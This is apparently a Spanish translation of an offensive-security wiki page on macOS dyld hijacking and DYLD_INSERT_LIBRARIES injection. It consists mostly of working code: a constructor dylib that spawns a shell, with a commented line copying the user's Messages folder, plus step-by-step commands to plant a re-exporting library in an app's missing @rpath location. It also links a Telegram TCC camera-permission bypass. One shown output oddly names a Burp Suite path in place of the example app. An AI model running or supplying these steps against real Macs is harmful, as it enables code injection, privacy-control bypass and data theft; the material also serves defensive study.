# <span class="translation-source-anchor" id="macos-dyld-hijacking--dyld_insert_libraries"></span>Secuestro de Dyld en macOS y DYLD_INSERT_LIBRARIES

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="dyld_insert_libraries-basic-example"></span>Ejemplo básico de DYLD_INSERT_LIBRARIES

**Biblioteca que se va a inyectar** para ejecutar un shell:

```c
// gcc -dynamiclib -o inject.dylib inject.c

#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
__attribute__((constructor))

void myconstructor(int argc, const char **argv)
{
    syslog(LOG_ERR, "[+] dylib injected in %s\n", argv[0]);
    printf("[+] dylib injected in %s\n", argv[0]);
    execv("/bin/bash", 0);
    //system("cp -r ~/Library/Messages/ /tmp/Messages/");
}
```

Binario que se va a atacar:

```c
// gcc hello.c -o hello
#include <stdio.h>

int main()
{
    printf("Hello, World!\n");
    return 0;
}
```

Inyección:

```bash
DYLD_INSERT_LIBRARIES=inject.dylib ./hello
```

## <span class="translation-source-anchor" id="ejemplo-de-dyld-hijacking"></span><span class="translation-source-anchor" id="dyld-hijacking-example"></span>Ejemplo de secuestro de Dyld

El binario vulnerable objetivo es `/Applications/VulnDyld.app/Contents/Resources/lib/binary`.

{{#tabs}}
{{#tab name="entitlements"}}

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash">codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>[...]com.apple.security.cs.disable-library-validation[...]
</strong></code></pre>

{{#endtab}}

{{#tab name="LC_RPATH"}}

```bash
# Check where are the @rpath locations
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep LC_RPATH -A 2
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/. (offset 12)
--
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/../lib2 (offset 12)
```

{{#endtab}}

{{#tab name="@rpath"}}

```bash
# Check libraries loaded using @rpath and the versions used
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep "@rpath" -A 3
         name @rpath/lib.dylib (offset 24)
   time stamp 2 Thu Jan  1 01:00:02 1970
      current version 1.0.0
compatibility version 1.0.0
# Check the versions
```

{{#endtab}}
{{#endtabs}}

Con la información anterior sabemos que **no está comprobando la firma de las bibliotecas cargadas** y que **está intentando cargar una biblioteca desde**:

- `/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib`
- `/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib`

Sin embargo, la primera no existe:

```bash
pwd
/Applications/VulnDyld.app

find ./ -name lib.dylib
./Contents/Resources/lib2/lib.dylib
```

Así que, ¡es posible secuestrarla! Crea una biblioteca que **ejecute código arbitrario y exporte las mismas funcionalidades** que la biblioteca legítima al volver a exportarla. Y recuerda compilarla con las versiones esperadas:

```objectivec:lib.m
#import <Foundation/Foundation.h>

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"[+] dylib hijacked in %s", argv[0]);
}
```

Compílalo:

```bash
gcc -dynamiclib -current_version 1.0 -compatibility_version 1.0 -framework Foundation /tmp/lib.m -Wl,-reexport_library,"/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" -o "/tmp/lib.dylib"
# Note the versions and the reexport
```

La ruta de reexportación creada en la biblioteca es relativa al cargador; cambiémosla por una ruta absoluta a la biblioteca que se exportará:

```bash
#Check relative
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
         cmd LC_REEXPORT_DYLIB
         cmdsize 48
         name @rpath/libjli.dylib (offset 24)

#Change the location of the library absolute to absolute path
install_name_tool -change @rpath/lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" /tmp/lib.dylib

# Check again
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
          cmd LC_REEXPORT_DYLIB
      cmdsize 128
         name /Applications/Burp Suite Professional.app/Contents/Resources/jre.bundle/Contents/Home/lib/libjli.dylib (offset 24)
```

Finalmente, simplemente cópialo en la **ubicación secuestrada**:

```bash
cp lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib"
```

Y **ejecuta** el binario y comprueba que se haya **cargado la biblioteca**:

<pre class="language-context"><code class="lang-context">"/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>2023-05-15 15:20:36.677 binary[78809:21797902] [+] dylib hijacked in /Applications/VulnDyld.app/Contents/Resources/lib/binary
</strong>Usage: [...]
</code></pre>

> [!TIP]
> Puedes encontrar un buen informe sobre cómo aprovechar esta vulnerabilidad para abusar de los permisos de cámara de Telegram en [https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/) <sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mayor-escala"></span><span class="translation-source-anchor" id="bigger-scale"></span>A mayor escala

Si planeas intentar inyectar bibliotecas en binarios inesperados, puedes revisar los mensajes de eventos para averiguar cuándo se carga la biblioteca dentro de un proceso (en este caso, elimina printf y la ejecución de `/bin/bash`).

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "[+] dylib"'
```

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Eludir TCC con Telegram en macOS](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)

{{#include ../../../../banners/hacktricks-training.md}}
